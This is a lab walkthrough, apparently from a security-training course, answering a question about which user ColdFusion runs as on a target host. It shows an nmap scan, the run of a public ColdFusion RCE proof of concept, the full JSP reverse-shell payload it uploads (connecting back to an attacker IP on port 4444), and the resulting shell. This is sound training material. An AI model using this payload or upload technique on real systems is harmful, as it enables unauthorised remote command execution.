# Section 24: Attacking ColdFusion

Module: 24. Attacking Common Applications

---

## Questions & Answers

### 1. What user is ColdFusion running as?

Context:
- NMAP scan the target:
```bash
┌─[eu-academy-4]─[10.10.15.191]─[htb-ac-2162140@htb-upvvvynamk-htb-cloud-com]─[~]
└──╼ [★]$ nmap -p- -sC -Pn 10.129.31.236 --open
Starting Nmap 7.95 ( https://nmap.org ) at 2026-11-18 22:33 EST
Stats: 0:04:42 elapsed; 0 hosts completed (1 up), 1 undergoing Connect Scan
Connect Scan Timing: About 38.98% done; ETC: 22:45 (0:07:21 remaining)
Stats: 0:04:43 elapsed; 0 hosts completed (1 up), 1 undergoing Connect Scan
Connect Scan Timing: About 39.21% done; ETC: 22:45 (0:07:20 remaining)
Stats: 0:07:29 elapsed; 0 hosts completed (1 up), 1 undergoing Connect Scan
Connect Scan Timing: About 61.65% done; ETC: 22:45 (0:04:39 remaining)
Stats: 0:07:31 elapsed; 0 hosts completed (1 up), 1 undergoing Connect Scan
Connect Scan Timing: About 61.65% done; ETC: 22:45 (0:04:41 remaining)
Stats: 0:07:33 elapsed; 0 hosts completed (1 up), 1 undergoing Connect Scan
Connect Scan Timing: About 61.66% done; ETC: 22:45 (0:04:42 remaining)
Stats: 0:07:35 elapsed; 0 hosts completed (1 up), 1 undergoing Connect Scan
Connect Scan Timing: About 61.66% done; ETC: 22:45 (0:04:44 remaining)
Nmap scan report for 10.129.31.236
Host is up (0.20s latency).
Not shown: 65532 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT      STATE SERVICE
135/tcp   open  msrpc
8500/tcp  open  fmtp
49154/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 907.74 seconds
```
- Use the RCE vulnerability POC: [link](https://www.exploit-db.com/exploits/50057)
- Change the `lhost`, `rhost` then run the script got the answer:
```bash
─[eu-academy-4]─[10.10.15.191]─[htb-ac-2162140@htb-upvvvynamk-htb-cloud-com]─[~]
└──╼ [★]$ python3 ./poc.py 

Generating a payload...
Payload size: 1498 bytes
Saved as: d85acc4b02ce4168881691d1bc6c15aa.jsp

Priting request...
Content-type: multipart/form-data; boundary=3b80de0b2d6042dcb1d353b6896f012f
Content-length: 1699

--3b80de0b2d6042dcb1d353b6896f012f
Content-Disposition: form-data; name="newfile"; filename="d85acc4b02ce4168881691d1bc6c15aa.txt"
Content-Type: text/plain

<%@page import="java.lang.*"%>
<%@page import="java.util.*"%>
<%@page import="java.io.*"%>
<%@page import="java.net.*"%>

<%
  class StreamConnector extends Thread
  {
    InputStream jv;
    OutputStream w3;

    StreamConnector( InputStream jv, OutputStream w3 )
    {
      this.jv = jv;
      this.w3 = w3;
    }

    public void run()
    {
      BufferedReader p4  = null;
      BufferedWriter qrm = null;
      try
      {
        p4  = new BufferedReader( new InputStreamReader( this.jv ) );
        qrm = new BufferedWriter( new OutputStreamWriter( this.w3 ) );
        char buffer[] = new char[8192];
        int length;
        while( ( length = p4.read( buffer, 0, buffer.length ) ) > 0 )
        {
          qrm.write( buffer, 0, length );
          qrm.flush();
        }
      } catch( Exception e ){}
      try
      {
        if( p4 != null )
          p4.close();
        if( qrm != null )
          qrm.close();
      } catch( Exception e ){}
    }
  }

  try
  {
    String ShellPath;
if (System.getProperty("os.name").toLowerCase().indexOf("windows") == -1) {
  ShellPath = new String("/bin/sh");
} else {
  ShellPath = new String("cmd.exe");
}

    Socket socket = new Socket( "10.10.15.191", 4444 );
    Process process = Runtime.getRuntime().exec( ShellPath );
    ( new StreamConnector( process.getInputStream(), socket.getOutputStream() ) ).start();
    ( new StreamConnector( socket.getInputStream(), process.getOutputStream() ) ).start();
  } catch( Exception e ) {}
%>

--3b80de0b2d6042dcb1d353b6896f012f--


Sending request and printing response...


		<script type="text/javascript">
			window.parent.OnUploadCompleted( 0, "/userfiles/file/d85acc4b02ce4168881691d1bc6c15aa.jsp/d85acc4b02ce4168881691d1bc6c15aa.txt", "d85acc4b02ce4168881691d1bc6c15aa.txt", "0" );
		</script>
	

Printing some information for debugging...
lhost: 10.10.15.191
lport: 4444
rhost: 10.129.31.236
rport: 8500
payload: d85acc4b02ce4168881691d1bc6c15aa.jsp

Deleting the payload...

Listening for connection...

Executing the payload...
Listening on 0.0.0.0 4444
Connection received on 10.129.31.236 49289







Microsoft Windows [Version 6.1.7600]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

C:\ColdFusion8\runtime\bin>whoami
whoami
arctic\tolis

C:\ColdFusion8\runtime\bin>
```

**Answer:** `arctic\tolis`

---

[Back to Module Index](./README.md)